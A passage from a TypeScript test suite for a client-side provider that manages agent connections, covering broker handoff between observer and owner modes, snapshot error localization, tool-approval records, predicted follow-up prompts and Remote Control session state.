        "/tmp/x",
        "sid",
        42,
        null,
        null,
        "observe_existing",
        false
      )
    })

    expect(firstDetach).toHaveBeenCalled()
    expect(h.attach).toHaveBeenCalledTimes(1)
    expect(h.attach).toHaveBeenCalledWith(
      "broker-child",
      { sinceSeq: undefined, reconnectMode: "cold" },
      expect.anything()
    )
    // Canonical state preserved (same object identity via connectionId key).
    expect(h.store!.getConnection(TAB)?.connectionId).toBe("broker-child")
    expect(h.store!.getConnection("broker-child")?.isDelegationChild).toBe(true)
    expect(h.acpConnect).not.toHaveBeenCalled()
  })

  it("handoff re-attaches when broker still alive, then owner connects on CONNECTION_REMOVED", async () => {
    h.acpFindConnectionForConversation.mockResolvedValue({
      connection_id: "broker-child",
      event_seq: 0,
    })
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(
        TAB,
        "claude_code",
        "/tmp/x",
        "sid",
        42,
        null,
        null,
        "observe_existing",
        false
      )
    })

    // Handoff: discovery always returns same broker → re-attach as observer.
    h.acpFindConnectionForConversation.mockResolvedValue({
      connection_id: "broker-child",
      event_seq: 1,
    })
    h.acpConnect.mockClear()
    vi.useFakeTimers()
    let handoff!: Promise<void>
    await act(async () => {
      handoff = h.actions!.connect(
        TAB,
        "claude_code",
        "/tmp/x",
        "sid",
        42,
        null,
        null,
        "own_or_observe",
        false
      )
    })
    await act(async () => {
      await vi.advanceTimersByTimeAsync(0)
      await vi.advanceTimersByTimeAsync(300)
      await vi.advanceTimersByTimeAsync(700)
      await vi.advanceTimersByTimeAsync(1500)
      await vi.advanceTimersByTimeAsync(2500)
      await handoff
    })
    vi.useRealTimers()

    expect(h.acpConnect).not.toHaveBeenCalled()
    expect(h.store!.getConnection(TAB)?.connectionId).toBe("broker-child")
    expect(h.store!.getConnection(TAB)?.isViewer).toBe(true)

    // Broker disappears → one-shot watcher re-invokes own_or_observe without focus.
    h.acpFindConnectionForConversation.mockResolvedValue(null)
    h.acpConnect.mockResolvedValue("owner-after-handoff")
    const handlers = latestAttachHandlers()
    await act(async () => {
      handlers.onDetached("connection_gone")
      // Flush microtask queue for handoff watcher.
      await Promise.resolve()
      await Promise.resolve()
    })

    await waitFor(() => {
      expect(h.acpConnect).toHaveBeenCalled()
    })
    expect(h.acpConnect).toHaveBeenCalledWith(
      "claude_code",
      "/tmp/x",
      "sid",
      undefined,
      {},
      42,
      null,
      null
    )
    expect(h.store!.getConnection(TAB)?.connectionId).toBe(
      "owner-after-handoff"
    )
    expect(h.store!.getConnection(TAB)?.isViewer).toBeFalsy()
  })

  it("handoff auth error re-attaches observer and owner connects after broker removed", async () => {
    h.acpFindConnectionForConversation.mockResolvedValue({
      connection_id: "broker-child",
      event_seq: 0,
    })
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(
        TAB,
        "claude_code",
        "/tmp/x",
        "sid",
        42,
        null,
        null,
        "observe_existing",
        false
      )
    })

    h.acpFindConnectionForConversation.mockRejectedValue({
      status: 401,
      message: "Unauthorized",
    })
    h.acpConnect.mockClear()
    await act(async () => {
      await h.actions!.connect(
        TAB,
        "claude_code",
        "/tmp/x",
        "sid",
        42,
        null,
        null,
        "own_or_observe",
        false
      )
    })
    expect(h.acpConnect).not.toHaveBeenCalled()
    expect(h.store!.getConnection(TAB)?.connectionId).toBe("broker-child")

    h.acpFindConnectionForConversation.mockResolvedValue(null)
    h.acpConnect.mockResolvedValue("owner-after-auth")
    const handlers = latestAttachHandlers()
    await act(async () => {
      handlers.onDetached("connection_gone")
      await Promise.resolve()
      await Promise.resolve()
    })
    await waitFor(() => {
      expect(h.acpConnect).toHaveBeenCalled()
    })
    expect(h.store!.getConnection(TAB)?.connectionId).toBe("owner-after-auth")
  })

  it("handoff discovers different live broker id and watches that id for removal", async () => {
    h.acpFindConnectionForConversation.mockResolvedValue({
      connection_id: "broker-a",
      event_seq: 0,
    })
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(
        TAB,
        "claude_code",
        "/tmp/x",
        "sid",
        42,
        null,
        null,
        "observe_existing",
        false
      )
    })

    h.acpFindConnectionForConversation.mockResolvedValue({
      connection_id: "broker-b",
      event_seq: 0,
    })
    h.acpConnect.mockClear()
    await act(async () => {
      await h.actions!.connect(
        TAB,
        "claude_code",
        "/tmp/x",
        "sid",
        42,
        null,
        null,
        "own_or_observe",
        false
      )
    })
    expect(h.acpConnect).not.toHaveBeenCalled()
    expect(h.store!.getConnection(TAB)?.connectionId).toBe("broker-b")

    h.acpFindConnectionForConversation.mockResolvedValue(null)
    h.acpConnect.mockResolvedValue("owner-from-b")
    // Detach for the watched broker-b subscription (latest attach).
    const handlers = latestAttachHandlers()
    await act(async () => {
      handlers.onDetached("connection_gone")
      await Promise.resolve()
      await Promise.resolve()
    })
    await waitFor(() => {
      expect(h.acpConnect).toHaveBeenCalled()
    })
    expect(h.store!.getConnection(TAB)?.connectionId).toBe("owner-from-b")
  })

  it("handoff re-entry fires on status_changed(disconnected) for watched broker (desktop path)", async () => {
    // Desktop has no EventStream onDetached — broker exit is status_changed.
    h.acpFindConnectionForConversation.mockResolvedValue({
      connection_id: "broker-child",
      event_seq: 0,
    })
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(
        TAB,
        "claude_code",
        "/tmp/x",
        "sid",
        42,
        null,
        null,
        "observe_existing",
        false
      )
    })

    h.acpFindConnectionForConversation.mockResolvedValue({
      connection_id: "broker-child",
      event_seq: 1,
    })
    h.acpConnect.mockClear()
    vi.useFakeTimers()
    let handoff!: Promise<void>
    await act(async () => {
      handoff = h.actions!.connect(
        TAB,
        "claude_code",
        "/tmp/x",
        "sid",
        42,
        null,
        null,
        "own_or_observe",
        false
      )
    })
    await act(async () => {
      await vi.advanceTimersByTimeAsync(0)
      await vi.advanceTimersByTimeAsync(300)
      await vi.advanceTimersByTimeAsync(700)
      await vi.advanceTimersByTimeAsync(1500)
      await vi.advanceTimersByTimeAsync(2500)
      await handoff
    })
    vi.useRealTimers()

    expect(h.acpConnect).not.toHaveBeenCalled()
    expect(h.store!.getConnection(TAB)?.connectionId).toBe("broker-child")

    h.acpFindConnectionForConversation.mockResolvedValue(null)
    h.acpConnect.mockResolvedValue("owner-after-disconnect-status")
    const handlers = latestAttachHandlers()
    // status_changed(disconnected) is the desktop firehose signal for broker exit.
    // Seq must be contiguous from lastAppliedSeq (0 → 1) or EventIngestor gaps.
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "broker-child",
      type: "status_changed",
      status: "disconnected",
    })
    await act(async () => {
      await Promise.resolve()
      await Promise.resolve()
    })
    await waitFor(() => {
      expect(h.acpConnect).toHaveBeenCalled()
    })
    expect(h.store!.getConnection(TAB)?.connectionId).toBe(
      "owner-after-disconnect-status"
    )
  })

  it("identical concurrent connect during handoff settle does not strand the tab", async () => {
    h.acpFindConnectionForConversation.mockResolvedValue({
      connection_id: "broker-child",
      event_seq: 0,
    })
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(
        TAB,
        "claude_code",
        "/tmp/x",
        "sid",
        42,
        null,
        null,
        "observe_existing",
        false
      )
    })

    // Handoff: first poll still alive; disappearance after the duplicate connect.
    let lookups = 0
    h.acpFindConnectionForConversation.mockImplementation(async () => {
      lookups += 1
      if (lookups <= 2) {
        return { connection_id: "broker-child", event_seq: lookups }
      }
      return null
    })
    h.acpConnect.mockClear()
    h.acpConnect.mockResolvedValue("owner-after-identical")
    vi.useFakeTimers()
    let handoff!: Promise<void>
    await act(async () => {
      handoff = h.actions!.connect(
        TAB,
        "claude_code",
        "/tmp/x",
        "sid",
        42,
        null,
        null,
        "own_or_observe",
        false
      )
    })
    // Mid-settle: identical connect must not cancel the delay and strand the tab.
    await act(async () => {
      await vi.advanceTimersByTimeAsync(0)
      void h.actions!.connect(
        TAB,
        "claude_code",
        "/tmp/x",
        "sid",
        42,
        null,
        null,
        "own_or_observe",
        false
      )
      await vi.advanceTimersByTimeAsync(300)
      await vi.advanceTimersByTimeAsync(700)
      await handoff
    })
    vi.useRealTimers()

    expect(h.acpConnect).toHaveBeenCalled()
    expect(h.store!.getConnection(TAB)?.connectionId).toBe(
      "owner-after-identical"
    )
  })

  it("observe_existing fails closed on malformed discovery payload", async () => {
    h.acpFindConnectionForConversation.mockResolvedValue({
      connection_id: "",
      event_seq: 0,
    } as { connection_id: string; event_seq: number })
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(
        TAB,
        "claude_code",
        "/tmp/x",
        "sid",
        42,
        null,
        null,
        "observe_existing",
        true
      )
    })
    expect(h.acpConnect).not.toHaveBeenCalled()
    expect(h.store!.getConnection(TAB)).toBeUndefined()
    // Stop immediately — do not burn the full retry schedule on garbage.
    expect(h.acpFindConnectionForConversation).toHaveBeenCalledTimes(1)
  })

  it("handoff auth error does not reattach after disconnect abandons the key", async () => {
    h.acpFindConnectionForConversation.mockResolvedValue({
      connection_id: "broker-child",
      event_seq: 0,
    })
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(
        TAB,
        "claude_code",
        "/tmp/x",
        "sid",
        42,
        null,
        null,
        "observe_existing",
        false
      )
    })

    let resolveAuth!: (err: unknown) => void
    const authPending = new Promise<never>((_, reject) => {
      resolveAuth = reject
    })
    h.acpFindConnectionForConversation.mockImplementation(
      () => authPending as Promise<null>
    )
    h.acpConnect.mockClear()
    h.attach.mockClear()

    let handoff!: Promise<void>
    await act(async () => {
      handoff = h.actions!.connect(
        TAB,
        "claude_code",
        "/tmp/x",
        "sid",
        42,
        null,
        null,
        "own_or_observe",
        false
      )
    })
    // Disconnect while discovery is still awaiting → abandon.
    await act(async () => {
      await h.actions!.disconnect(TAB)
    })
    const attachCallsAfterDisconnect = h.attach.mock.calls.length
    await act(async () => {
      resolveAuth({ status: 401, message: "Unauthorized" })
      await handoff
    })
    // Must not re-attach after abandon (would resurrect a disconnected tab).
    expect(h.attach.mock.calls.length).toBe(attachCallsAfterDisconnect)
    expect(h.acpConnect).not.toHaveBeenCalled()
  })

  it("disconnectAll cancels observer delays and handoff watchers", async () => {
    vi.useFakeTimers()
    h.acpFindConnectionForConversation.mockResolvedValue(null)
    await mountProvider()
    let pending!: Promise<void>
    await act(async () => {
      pending = h.actions!.connect(
        TAB,
        "claude_code",
        "/tmp/x",
        "sid",
        42,
        null,
        null,
        "observe_existing",
        true
      )
    })
    await act(async () => {
      await vi.advanceTimersByTimeAsync(0)
    })
    const lookupsBefore = h.acpFindConnectionForConversation.mock.calls.length
    await act(async () => {
      await h.actions!.disconnectAll()
      await vi.advanceTimersByTimeAsync(10_000)
      await pending
    })
    vi.useRealTimers()
    expect(h.acpFindConnectionForConversation.mock.calls.length).toBe(
      lookupsBefore
    )
    expect(h.acpConnect).not.toHaveBeenCalled()
  })

  it("handoff re-entry microtask is cancelled by disconnect before it runs", async () => {
    // After re-attach, broker removal queues own_or_observe. Close before the
    // microtask runs must not start owner ACP (Task 5 r3 Important 1).
    await mountProvider()
    h.acpFindConnectionForConversation.mockResolvedValue({
      connection_id: "broker-child",
      event_seq: 0,
    })

    h.toastWarning.mockClear()
    await act(async () => {
      await h.actions!.connect(
        TAB,
        "claude_code",
        "/tmp/x",
        "sid",
        42,
        null,
        null,
        "observe_existing",
        false
      )
    })

    h.acpFindConnectionForConversation.mockResolvedValue({
      connection_id: "broker-child",
      event_seq: 1,
    })
    h.acpConnect.mockClear()
    vi.useFakeTimers()
    let handoff!: Promise<void>
    await act(async () => {
      handoff = h.actions!.connect(
        TAB,
        "claude_code",
        "/tmp/x",
        "sid",
        42,
        null,
        null,
        "own_or_observe",
        false
      )
    })
    await act(async () => {
      await vi.advanceTimersByTimeAsync(0)
      await vi.advanceTimersByTimeAsync(300)
      await vi.advanceTimersByTimeAsync(700)
      await vi.advanceTimersByTimeAsync(1500)
      await vi.advanceTimersByTimeAsync(2500)
      await handoff
    })
    vi.useRealTimers()
    expect(h.acpConnect).not.toHaveBeenCalled()
    expect(h.store!.getConnection(TAB)?.connectionId).toBe("broker-child")

    h.acpFindConnectionForConversation.mockResolvedValue(null)
    h.acpConnect.mockResolvedValue("owner-should-not-spawn")
    const handlers = latestAttachHandlers()

    // Detach queues re-entry microtask; disconnect cancels it before flush.
    await act(async () => {
      handlers.onDetached("connection_gone")
      // Do NOT await Promise.resolve yet — cancel first.
      await h.actions!.disconnect(TAB)
      await Promise.resolve()
      await Promise.resolve()
    })

    // Drain any residual async connect work.
    await act(async () => {
      await Promise.resolve()
      await Promise.resolve()
    })

    expect(h.acpConnect).not.toHaveBeenCalled()
    expect(h.store!.getConnection(TAB)).toBeUndefined()
  })

  it("handoff re-entry microtask is cancelled by relock (observe_existing) before it runs", async () => {
    h.acpFindConnectionForConversation.mockResolvedValue({
      connection_id: "broker-child",
      event_seq: 0,
    })
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(
        TAB,
        "claude_code",
        "/tmp/x",
        "sid",
        42,
        null,
        null,
        "observe_existing",
        false
      )
    })

    h.acpFindConnectionForConversation.mockResolvedValue({
      connection_id: "broker-child",
      event_seq: 1,
    })
    h.acpConnect.mockClear()
    vi.useFakeTimers()
    let handoff!: Promise<void>
    await act(async () => {
      handoff = h.actions!.connect(
        TAB,
        "claude_code",
        "/tmp/x",
        "sid",
        42,
        null,
        null,
        "own_or_observe",
        false
      )
    })
    await act(async () => {
      await vi.advanceTimersByTimeAsync(0)
      await vi.advanceTimersByTimeAsync(300)
      await vi.advanceTimersByTimeAsync(700)
      await vi.advanceTimersByTimeAsync(1500)
      await vi.advanceTimersByTimeAsync(2500)
      await handoff
    })
    vi.useRealTimers()
    expect(h.acpConnect).not.toHaveBeenCalled()

    // Relock wants observe_existing again; broker is still discoverable.
    h.acpFindConnectionForConversation.mockResolvedValue({
      connection_id: "broker-child",
      event_seq: 2,
    })
    h.acpConnect.mockResolvedValue("owner-should-not-spawn")
    const handlers = latestAttachHandlers()

    await act(async () => {
      handlers.onDetached("connection_gone")
      // Intent change before re-entry microtask runs — must not own-spawn.
      void h.actions!.connect(
        TAB,
        "claude_code",
        "/tmp/x",
        "sid",
        42,
        null,
        null,
        "observe_existing",
        false
      )
      await Promise.resolve()
      await Promise.resolve()
    })

    await waitFor(() => {
      expect(h.store!.getConnection(TAB)?.connectionId).toBe("broker-child")
    })
    expect(h.acpConnect).not.toHaveBeenCalled()
    expect(h.store!.getConnection(TAB)?.isViewer).toBe(true)
  })

  it("confirmed-null handoff owns when another observer alias keeps dead broker entry", async () => {
    // Tab A handoff confirms broker null while Tab B still aliases the same
    // connectionId-keyed entry. dropReleasedHandoffBrokerEntry returns early;
    // orphan rescue must not rebind Tab A to the dead broker (Task 5 r3 I2).
    const TAB_B = "conv-1-claude_code-42-other-tab"
    await mountProvider()
    act(() => {
      h.actions!.attachDelegationChild({
        connectionId: "broker-child",
        parentConnectionId: "parent",
        parentToolUseId: "tool-1",
        agentType: "claude_code",
      })
    })
    const handlers = latestAttachHandlers()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "broker-child",
      type: "session_started",
      session_id: "sid",
    })
    expect(h.store!.getConnection("broker-child")?.sessionId).toBe("sid")

    h.acpFindConnectionForConversation.mockResolvedValue({
      connection_id: "broker-child",
      event_seq: 0,
    })
    await act(async () => {
      await h.actions!.connect(
        TAB,
        "claude_code",
        "/tmp/x",
        "sid",
        42,
        null,
        null,
        "observe_existing",
        false
      )
    })
    await act(async () => {
      await h.actions!.connect(
        TAB_B,
        "claude_code",
        "/tmp/x",
        "sid",
        42,
        null,
        null,
        "observe_existing",
        false
      )
    })
    expect(h.store!.getConnection(TAB)?.connectionId).toBe("broker-child")
    expect(h.store!.getConnection(TAB_B)?.connectionId).toBe("broker-child")

    // Handoff for TAB only: one still-alive poll, then confirmed null.
    // Keep discovery null after so post-handoff path cannot re-observe.
    let handoffLookups = 0
    h.acpFindConnectionForConversation.mockImplementation(async () => {
      handoffLookups += 1
      if (handoffLookups <= 1) {
        return { connection_id: "broker-child", event_seq: handoffLookups }
      }
      return null
    })
    h.acpConnect.mockClear()
    h.acpConnect.mockResolvedValue("owner-after-multi-alias-null")
    h.attach.mockClear()

    vi.useFakeTimers()
    let handoff!: Promise<void>
    await act(async () => {
      handoff = h.actions!.connect(
        TAB,
        "claude_code",
        "/tmp/x",
        "sid",
        42,
        null,
        null,
        "own_or_observe",
        false
      )
    })
    await act(async () => {
      await vi.advanceTimersByTimeAsync(0)
      await vi.advanceTimersByTimeAsync(300)
      await handoff
    })
    vi.useRealTimers()

    // Owner spawn for releasing tab — not viewer re-bind to dead broker.
    expect(h.acpConnect).toHaveBeenCalledTimes(1)
    expect(h.acpConnect).toHaveBeenCalledWith(
      "claude_code",
      "/tmp/x",
      "sid",
      undefined,
      {},
      42,
      null,
      null
    )
    expect(h.store!.getConnection(TAB)?.connectionId).toBe(
      "owner-after-multi-alias-null"
    )
    expect(h.store!.getConnection(TAB)?.isViewer).toBeFalsy()
    // Other observer alias may still reference the retained broker entry.
    expect(h.store!.getConnection(TAB_B)?.connectionId).toBe("broker-child")
  })

  // A client that attached after the empty turn has the snapshot as its ONLY
  // channel for the session's error — it lands exactly like the live event
  // would have: localized by code.
  it("presents a snapshot error the way the live event would have", async () => {
    const handlers = await connectOwner()
    h.notifyDesktop.mockClear()

    h.denormalizeSnapshot.mockReturnValue(
      snapshotPatch({
        eventSeq: 5,
        lastError: "agent ended the turn without producing any response.",
        lastErrorCode: "turn_failed_empty",
      })
    )
    hydrateSnapshot(handlers, {
      event_seq: 5,
    } as unknown as LiveSessionSnapshot)

    const conn = h.store!.getConnection(TAB)!
    // Localized by code (the mock echoes the key), NOT the raw English text a
    // refreshed browser used to show instead of what the live client saw.
    expect(conn.error).toMatch(/^backendErrors\.turnFailedEmpty(\(|$)/)
    // History raises nothing — no notification, no OS notification.
    expect(h.toastError).not.toHaveBeenCalled()
    expect(h.recordAlert).not.toHaveBeenCalled()
    expect(h.notifyDesktop).not.toHaveBeenCalled()
  })

  it("keeps a code-less snapshot error verbatim", async () => {
    const handlers = await connectOwner()
    h.denormalizeSnapshot.mockReturnValue(
      snapshotPatch({ eventSeq: 5, lastError: "some older error" })
    )
    hydrateSnapshot(handlers, {
      event_seq: 5,
    } as unknown as LiveSessionSnapshot)
    expect(h.store!.getConnection(TAB)!.error).toBe("some older error")
  })

  it("never turns a replayed action verdict into the session's error", async () => {
    // A refused mode switch was a notification when it happened. The backend
    // still keeps it as `last_error`; a refresh must not make it the session's
    // standing error.
    const handlers = await connectOwner()
    h.toastError.mockClear()
    h.denormalizeSnapshot.mockReturnValue(
      snapshotPatch({
        eventSeq: 5,
        lastError: "Failed to set mode: Invalid params",
        lastErrorCode: "set_mode_failed",
      })
    )
    hydrateSnapshot(handlers, {
      event_seq: 5,
    } as unknown as LiveSessionSnapshot)
    expect(h.store!.getConnection(TAB)!.error).toBeNull()
    expect(h.toastError).not.toHaveBeenCalled()
  })

  it("keeps the session's error when the snapshot's latest was only a click verdict", async () => {
    // The backend keeps one `last_error`. A mode switch refused AFTER the turn
    // failed overwrites it there — but says nothing about the failed turn,
    // whose error this client still holds.
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "error",
      message: "raw",
      agent_type: "claude_code",
      code: "turn_failed_refusal",
      terminal: false,
    })
    h.denormalizeSnapshot.mockReturnValue(
      snapshotPatch({
        eventSeq: 5,
        lastError: "Failed to set mode: Invalid params",
        lastErrorCode: "set_mode_failed",
      })
    )
    hydrateSnapshot(handlers, {
      event_seq: 5,
    } as unknown as LiveSessionSnapshot)
    expect(h.store!.getConnection(TAB)!.error).toMatch(
      /^backendErrors\.turnFailedRefusal/
    )
  })
})

describe("tool approvals", () => {
  async function connectOwner(): Promise<AttachHandlers> {
    h.acpFindConnectionForConversation.mockResolvedValue(null)
    h.acpGetAgentStatus.mockResolvedValue({
      agent_type: "claude_code",
      enabled: true,
      available: true,
      installed_version: "1.0.0",
      host_tools_agent_mode: false,
      is_acp_adapter: true,
    })
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    return latestAttachHandlers()
  }

  function approval(
    toolCallId: string,
    optionKind: string,
    decidedAt: string
  ): ToolApprovalInfo {
    return {
      tool_call_id: toolCallId,
      option_kind: optionKind,
      option_name: optionKind,
      origin: "user",
      decided_at: decidedAt,
    }
  }

  it("records each answered request by its tool call", async () => {
    const handlers = await connectOwner()
    const first = approval("tc-1", "allow_once", "2026-10-22T09:00:00Z")
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "tool_approval",
      approval: first,
    })
    expect(h.store!.getConnection(TAB)!.toolApprovals).toEqual({
      "tc-1": first,
    })
  })

  it("lets even a stale snapshot add calls, never walk one back", async () => {
    const handlers = await connectOwner()
    const live = approval("tc-1", "reject_once", "2026-10-22T09:05:00Z")
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "tool_approval",
      approval: live,
    })
    // Generated before that answer (eventSeq 1 <= lastAppliedSeq 3): its
    // earlier record of tc-1 must not replace the live one, but tc-2 — answered
    // before this client attached — is news.
    const earlier = approval("tc-2", "allow_always", "2026-10-22T08:00:00Z")
    h.denormalizeSnapshot.mockReturnValue({
      ...snapshotBase(),
      eventSeq: 1,
      toolApprovals: [
        approval("tc-1", "allow_once", "2026-10-22T09:00:00Z"),
        earlier,
      ],
    })
    hydrateSnapshot(handlers, {
      event_seq: 1,
    } as unknown as LiveSessionSnapshot)
    expect(h.store!.getConnection(TAB)!.toolApprovals).toEqual({
      "tc-1": live,
      "tc-2": earlier,
    })
  })
})

describe("predicted follow-up prompt (claude-agent-acp 0.92.0)", () => {
  async function connectOwner(): Promise<AttachHandlers> {
    h.acpFindConnectionForConversation.mockResolvedValue(null)
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    return latestAttachHandlers()
  }

  const suggestion = () => h.store!.getConnection(TAB)!.promptSuggestion

  it("holds the offer between turns, drops a withdrawn one, and spends it on the next prompt", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "connected",
    })
    expect(suggestion()).toBeNull()

    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "prompt_suggestion",
      text: "Run the tests",
    })
    expect(suggestion()).toBe("Run the tests")

    // The adapter withdraws it (the clear at the next prompt, or a reset).
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "prompt_suggestion",
      text: null,
    })
    expect(suggestion()).toBeNull()

    // A blank one is no offer at all.
    emitAcpEvent(handlers, {
      seq: 4,
      connection_id: "spawned-conn",
      type: "prompt_suggestion",
      text: "   ",
    })
    expect(suggestion()).toBeNull()

    // A prompt spends it at once, before the adapter's own clear arrives.
    emitAcpEvent(handlers, {
      seq: 5,
      connection_id: "spawned-conn",
      type: "prompt_suggestion",
      text: "commit this",
    })
    emitAcpEvent(handlers, {
      seq: 6,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    expect(suggestion()).toBeNull()

    // The turn's own prediction lands after it ends.
    emitAcpEvent(handlers, {
      seq: 7,
      connection_id: "spawned-conn",
      type: "turn_complete",
      session_id: "sess-1",
      stop_reason: "end_turn",
      mark_awaiting_reply: false,
    })
    emitAcpEvent(handlers, {
      seq: 8,
      connection_id: "spawned-conn",
      type: "prompt_suggestion",
      text: "push it",
    })
    expect(suggestion()).toBe("push it")
  })

  it("drops the offer when the connection moves to another session (a fork), as the backend does", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_started",
      session_id: "sess-1",
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "prompt_suggestion",
      text: "Run the tests",
    })
    // The same session announced again keeps it.
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "session_started",
      session_id: "sess-1",
    })
    expect(suggestion()).toBe("Run the tests")
    emitAcpEvent(handlers, {
      seq: 4,
      connection_id: "spawned-conn",
      type: "session_started",
      session_id: "sess-fork",
    })
    expect(suggestion()).toBeNull()
  })

  it("recovers the offer from a fresh snapshot but never brings a spent one back", async () => {
    const handlers = await connectOwner()
    h.denormalizeSnapshot.mockReturnValue({
      ...snapshotBase(),
      eventSeq: 5,
      promptSuggestion: "Run the tests",
    })
    hydrateSnapshot(handlers, {
      event_seq: 5,
    } as unknown as LiveSessionSnapshot)
    expect(suggestion()).toBe("Run the tests")

    emitAcpEvent(handlers, {
      seq: 6,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    expect(suggestion()).toBeNull()

    // Taken before that prompt (eventSeq 5 <= lastAppliedSeq 6): stale.
    hydrateSnapshot(handlers, {
      event_seq: 5,
    } as unknown as LiveSessionSnapshot)
    expect(suggestion()).toBeNull()
  })
})

describe("Claude Code's Remote Control (claude-agent-acp 0.93.0)", () => {
  async function connectOwner(): Promise<AttachHandlers> {
    h.acpFindConnectionForConversation.mockResolvedValue(null)
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    return latestAttachHandlers()
  }

  const remoteControl = () => h.store!.getConnection(TAB)!.remoteControl
  const SESSION_URL = "https://claude.ai/code/session_01"

  it("follows the adapter's on and off across turns, and goes with the connection", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "remote_control",
      remote_control: { session_url: SESSION_URL },
    })
    expect(remoteControl()).toEqual({ session_url: SESSION_URL })

    // Turns come and go without touching it.
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "turn_complete",
      session_id: "sess-1",
      stop_reason: "end_turn",
      mark_awaiting_reply: false,
    })
    expect(remoteControl()).toEqual({ session_url: SESSION_URL })

    emitAcpEvent(handlers, {
      seq: 4,
      connection_id: "spawned-conn",
      type: "remote_control",
      remote_control: null,
    })
    expect(remoteControl()).toBeNull()

    // A dead connection takes it along: the CLI it ran in is gone.
    emitAcpEvent(handlers, {
      seq: 5,
      connection_id: "spawned-conn",
      type: "remote_control",
      remote_control: { session_url: null },
    })
    expect(remoteControl()).toEqual({ session_url: null })
    emitAcpEvent(handlers, {
      seq: 6,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "disconnected",
    })
    expect(remoteControl()).toBeNull()
  })

  it("drops it when the connection moves to another session (a fork), as the backend does", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_started",
      session_id: "sess-1",
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "remote_control",
      remote_control: { session_url: SESSION_URL },
    })
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "session_started",
      session_id: "sess-1",
    })
    expect(remoteControl()).toEqual({ session_url: SESSION_URL })
    emitAcpEvent(handlers, {
      seq: 4,
      connection_id: "spawned-conn",
      type: "session_started",
      session_id: "sess-fork",
    })
    expect(remoteControl()).toBeNull()
  })

  it("recovers it from a fresh snapshot", async () => {
    const handlers = await connectOwner()
    h.denormalizeSnapshot.mockReturnValue({
      ...snapshotBase(),
      eventSeq: 5,
      remoteControl: { session_url: SESSION_URL },
    })
    hydrateSnapshot(handlers, {
      event_seq: 5,
    } as unknown as LiveSessionSnapshot)
    expect(remoteControl()).toEqual({ session_url: SESSION_URL })
  })

  it("keeps the idle sweep off the connection while it is on", async () => {
    vi.useFakeTimers()
    try {
      const handlers = await connectOwner()
      emitAcpEvent(handlers, {
        seq: 1,
        connection_id: "spawned-conn",
        type: "turn_complete",
        stop_reason: "end_turn",
        mark_awaiting_reply: false,
      } as EventEnvelope)
      emitAcpEvent(handlers, {
        seq: 2,
        connection_id: "spawned-conn",
        type: "remote_control",
        remote_control: { session_url: SESSION_URL },
      })
      // Nothing shows it any more: the user moved on, the phone took over.
      h.actions!.setActiveKey("some-other-surface")
      await act(async () => {
        await vi.advanceTimersByTimeAsync(
          CONNECTION_IDLE_TIMEOUT_MS + IDLE_SWEEP_INTERVAL_MS + 1000
        )
      })
      expect(h.acpDisconnect).not.toHaveBeenCalled()

      // Turned off, it is an idle connection like any other.
      emitAcpEvent(handlers, {
        seq: 3,
        connection_id: "spawned-conn",
        type: "remote_control",
        remote_control: null,
      })
      await act(async () => {
        await vi.advanceTimersByTimeAsync(
          CONNECTION_IDLE_TIMEOUT_MS + IDLE_SWEEP_INTERVAL_MS + 1000
        )
      })
      expect(h.acpDisconnect).toHaveBeenCalledWith("spawned-conn", true)
    } finally {
      vi.useRealTimers()
    }
  })

  it("lets the idle sweep take Remote Control that started with the session, until the user's own /remote-control", async () => {
    vi.useFakeTimers()
    try {
      const handlers = await connectOwner()
      emitAcpEvent(handlers, {
        seq: 1,
        connection_id: "spawned-conn",
        type: "turn_complete",
        stop_reason: "end_turn",
        mark_awaiting_reply: false,
      } as EventEnvelope)
      emitAcpEvent(handlers, {
        seq: 2,
        connection_id: "spawned-conn",
        type: "remote_control",
        remote_control: { session_url: SESSION_URL, at_startup: true },
      })
      expect(remoteControl()).toEqual({
        session_url: SESSION_URL,
        at_startup: true,
      })
      // The user's `/remote-control` hands the same remote session over.
      emitAcpEvent(handlers, {
        seq: 3,
        connection_id: "spawned-conn",
        type: "remote_control",
        remote_control: { session_url: SESSION_URL },
      })
      expect(remoteControl()).toEqual({ session_url: SESSION_URL })
